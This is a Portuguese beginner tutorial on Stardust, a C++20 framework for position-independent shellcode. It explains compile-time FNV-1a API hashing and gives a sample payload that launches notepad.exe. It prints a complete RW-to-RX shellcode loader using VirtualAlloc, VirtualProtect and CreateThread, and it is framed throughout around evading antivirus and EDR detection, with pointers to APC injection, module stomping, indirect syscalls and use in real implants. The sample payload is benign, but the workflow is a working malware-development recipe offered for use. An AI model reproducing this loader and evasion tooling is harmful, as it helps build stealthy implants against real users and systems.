# 📘 5.2 — Stardust: Framework de Shellcode PIC em C++20 — Nível Iniciante

> **Objetivo:** Entender o que é o Stardust, por que ele é mais furtivo que o Msfvenom e o Donut, como funciona o hashing de API em tempo de compilação (FNV-1a), como escrever um payload em C++20, e como compilar e testar. Escrito para quem nunca ouviu falar de Stardust, de shellcode PIC ou de FNV-1a.

---

## 🧩 1. O Conceito (com suas palavras)

O **Stardust** é um **framework/template** em C++20 para criar **shellcode independente de posição** (PIC — Position Independent Code). Ele **não é** uma ferramenta que gera payloads prontos (como o Msfvenom) nem um conversor de binários (como o Donut). Ele é uma **tela em branco** onde você escreve o seu próprio código C++, e o sistema de compilação o transforma em um **`.bin` bruto** que pode ser executado como shellcode em qualquer lugar da memória.

**Por que isso importa?**
Porque o Msfvenom e o Donut têm **assinaturas conhecidas** (os EDRs os detectam facilmente). O Stardust **não tem um stub compartilhado**: cada configuração é diferente, porque a lógica é **sua**. A superfície de detecção é **muito menor**.

**Analogia:** O Msfvenom e o Donut são como **comprar um bolo pronto** (todo mundo conhece o sabor). O Stardust é como **assar o seu próprio bolo** (ninguém sabe o que tem dentro, a não ser você).

---

## 🧠 2. A Lógica: Como o Stardust Funciona (Passo a Passo)

### 2.1 Hashing de API em Tempo de Compilação (FNV-1a)

Todos os nomes de funções da API e nomes de módulos são **criptografados em tempo de compilação** usando **FNV-1a**. O binário contém apenas **constantes numéricas** — **nenhuma string legível** que o AV/EDR possa identificar.

**Ao chamar `RESOLVE_API(module_base, MessageBoxA)`, o compilador calcula o hash de `"MessageBoxA"` em tempo de compilação.** O runtime usa esse hash para percorrer a tabela de exportação. A string `"MessageBoxA"` **nunca aparece** no binário.

### 2.2 `symbol<T>()` — Literais de String Independentes de Posição

Em C++ padrão, literais de string são armazenados em uma seção `.rodata`/`.rdata` em um **endereço fixo**. O shellcode **não tem endereço fixo** (ele é injetado em qualquer lugar da memória), então essas strings seriam **quebradas** após a realocação.

`symbol<const char*>("user32.dll")` gera uma **referência independente de posição** para a string. A string é incorporada em relação ao **ponteiro de instrução atual** (RIP-relative), tornando-a válida independentemente de onde o shellcode for armazenado.

### 2.3 `DBG_PRINTF` — Saída de Depuração

Disponível **apenas em builds de debug** (`make x64-debug`). Imprime em um canal de debug visível no log do x64dbg. **Removido completamente** das builds de release (`make x64`).

### 2.4 Suporte a 32 e 64 bits

| Comando | O que faz |
| :--- | :--- |
| `make x64-debug` | 64 bits, debug. |
| `make x64` | 64 bits, release. |
| `make x86-debug` | 32 bits, debug. |
| `make x86` | 32 bits, release. |

**Saída:** `bin/stardust.x64.bin` ou `bin/stardust.x86.bin`.

### 2.5 O Bootstrap Interno

Quando o shellcode é executado:
1. O **bootstrap interno** do Stardust encontra a base da `kernel32` via **PEB walk**.
2. Resolve APIs do bootstrap (`LoadLibraryA`, `GetProcAddress`, etc.).
3. Chama a sua função `instance::start()`.
4. A sua lógica de payload é executada.

---

## 💻 3. O Código: Escrevendo um Payload no Stardust (Linha por Linha)

### 3.1 A Estrutura do `instance::start()`

Tudo entra em `instance::start()` em `src/main.cc`:

```cpp
auto declfn instance::start(
    _In_ void* arg
) -> void {
    // A sua lógica de payload aqui
}
```

**O que cada linha faz:**
- `auto declfn instance::start(_In_ void* arg) -> void` → define a função `start`, que é o **ponto de entrada** do seu payload.
- `_In_ void* arg` → um argumento opcional (pode ser ignorado).

### 3.2 Carregando uma DLL

```cpp
const auto user32 = kernel32.LoadLibraryA(
    symbol<const char*>("user32.dll")
);
```

**O que cada linha faz:**
- `kernel32` → um objeto **pré-inicializado** na instância Stardust (ele já resolveu a `kernel32` via PEB walk).
- `LoadLibraryA` → o método para carregar a DLL.
- `symbol<const char*>("user32.dll")` → a string `"user32.dll"` como **referência independente de posição**.

### 3.3 Resolvendo uma Função

```cpp
auto* msgbox = RESOLVE_API(
    reinterpret_cast<uintptr_t>(user32),
    MessageBoxA
);
msgbox(nullptr,
    symbol<const char*>("Hello world"),
    symbol<const char*>("caption"),
    MB_OK
);
```

**O que cada linha faz:**
- `RESOLVE_API(module_base, MessageBoxA)` → resolve a função `MessageBoxA` na `user32.dll`. O nome `MessageBoxA` é **criptografado em tempo de compilação** (FNV-1a); não há string no binário.
- `msgbox(...)` → chama a função `MessageBoxA` com os argumentos.

### 3.4 Exemplo Mínimo: Iniciar o `notepad.exe`

```cpp
auto declfn instance::start(_In_ void* arg) -> void {
    const auto k32 = kernel32.LoadLibraryA(
        symbol<const char*>("kernel32.dll"));

    auto* createproc = RESOLVE_API(
        reinterpret_cast<uintptr_t>(k32), CreateProcessA);

    DBG_PRINTF("CreateProcessA @ %p\n", createproc);

    STARTUPINFOA si = {};
    PROCESS_INFORMATION pi = {};
    si.cb = sizeof(si);

    createproc(
        symbol<const char*>("C:\\Windows\\System32\\notepad.exe"),
        nullptr, nullptr, nullptr,
        FALSE, 0, nullptr, nullptr,
        &si, &pi
    );

    if (pi.hProcess) {
        DBG_PRINTF("process created\n");
    }
}
```

**O que cada linha faz:**
- `kernel32.LoadLibraryA(...)` → carrega a `kernel32.dll`.
- `RESOLVE_API(..., CreateProcessA)` → resolve a `CreateProcessA`.
- `DBG_PRINTF(...)` → imprime o endereço da função (só em debug).
- `STARTUPINFOA si` / `PROCESS_INFORMATION pi` → as estruturas para o `CreateProcessA`.
- `createproc(...)` → chama a `CreateProcessA` para iniciar o `notepad.exe`.

### 3.5 Compilação

```bash
make x64-debug   # build de debug: inclui DBG_PRINTF
make x64         # build de release: stripped, menor, sem strings de debug
```

**Saída:** `bin/stardust.x64.bin` (o shellcode bruto).

### 3.6 Extraindo os Bytes do Shellcode

```bash
xxd -i bin/stardust.x64.bin
```

**Saída (exemplo):**
```c
unsigned char stardust_x64_bin[] = {
  0x56, 0x48, 0x89, 0xe6, ...
};
unsigned int stardust_x64_bin_len = 816;
```

Copie este array para o seu **carregador** ou **injetor** como payload.

### 3.7 O Carregador Clássico (Execução Mais Simples)

```cpp
#include <windows.h>

unsigned char shellcode[] = { /* a sua saída do xxd */ };
unsigned int payloadLen = sizeof(shellcode);

int main(void) {
    void* buf = VirtualAlloc(
        0, payloadLen,
        MEM_COMMIT | MEM_RESERVE,
        PAGE_READWRITE
    );

    RtlMoveMemory(buf, shellcode, payloadLen);

    DWORD old;
    VirtualProtect(buf, payloadLen, PAGE_EXECUTE_READ, &old);

    HANDLE th = CreateThread(
        0, 0,
        (LPTHREAD_START_ROUTINE)buf,
        0, 0, 0
    );
    WaitForSingleObject(th, INFINITE);
    return 0;
}
```

**O que cada linha faz:**
- `VirtualAlloc(..., PAGE_READWRITE)` → aloca memória **RW** (leitura/escrita).
- `RtlMoveMemory` → copia o shellcode para a memória.
- `VirtualProtect(..., PAGE_EXECUTE_READ, ...)` → muda a proteção para **RX** (leitura/execução).
- `CreateThread` → executa o shellcode em uma thread.

**Atenção:** o `VirtualAlloc` com `PAGE_READWRITE` + `VirtualProtect` para `PAGE_EXECUTE_READ` é o padrão **RW → RX** (mais furtivo que `PAGE_EXECUTE_READWRITE`).

---

## 🔬 4. O Teste (O Que Fazer para Provar que Entendeu)

1. **Compile** o Stardust com `make x64-debug`.
2. **Extraia** os bytes do shellcode com `xxd -i bin/stardust.x64.bin`.
3. **Cole** o array no carregador clássico.
4. **Compile e rode** o carregador. O `notepad.exe` deve abrir.
5. **Compile** o Stardust com `make x64` (release) e repita. O `notepad.exe` deve abrir, mas **sem** as saídas de debug.
6. **Conclusão:** Se o `notepad.exe` abriu, você **entendeu** o Stardust.

---

## ⚠️ 5. O Que Pode Dar Errado (e Como Corrigir)

- **O `LoadLibraryA` falha:** verifique se o nome da DLL está correto e se o `symbol<>` está sendo usado corretamente.
- **O `RESOLVE_API` retorna `NULL`:** verifique se o nome da função está correto (o hash FNV-1a precisa bater).
- **O EDR vê:** o **carregador** que executa o shellcode ainda usa `VirtualAlloc` + `VirtualProtect` + `CreateThread` em uma região recém-alocada — o **IOC padrão** de executor de shellcode. Se o seu payload realizar alguma ação detectável (como iniciar um processo suspeito, injetar código no LSASS, etc.), a **detecção comportamental** ainda será acionada. Os bytes do shellcode podem conter padrões reconhecíveis se a sua lógica incluir sequências comuns de chamadas de API que os EDRs reconhecem pelo padrão do opcode.

---

## 📚 6. Para Ir Além (O Que Estudar Depois)

- **Stardust + criptografia:** adicione uma camada de criptografia (XOR, AES, Speck, RC4) no shellcode antes de incorporá-lo.
- **Carregadores alternativos:** estude carregadores que não usam `VirtualAlloc` + `CreateThread` (ex: **APC injection**, **module stomping**).
- **Syscalls indiretas:** combine o Stardust com as técnicas de syscall indireta (módulo 4.7) para evitar os hooks do EDR.
- **Stardust em produção:** estude como o C5pider (o autor do Stardust) usa o framework em implantes reais.

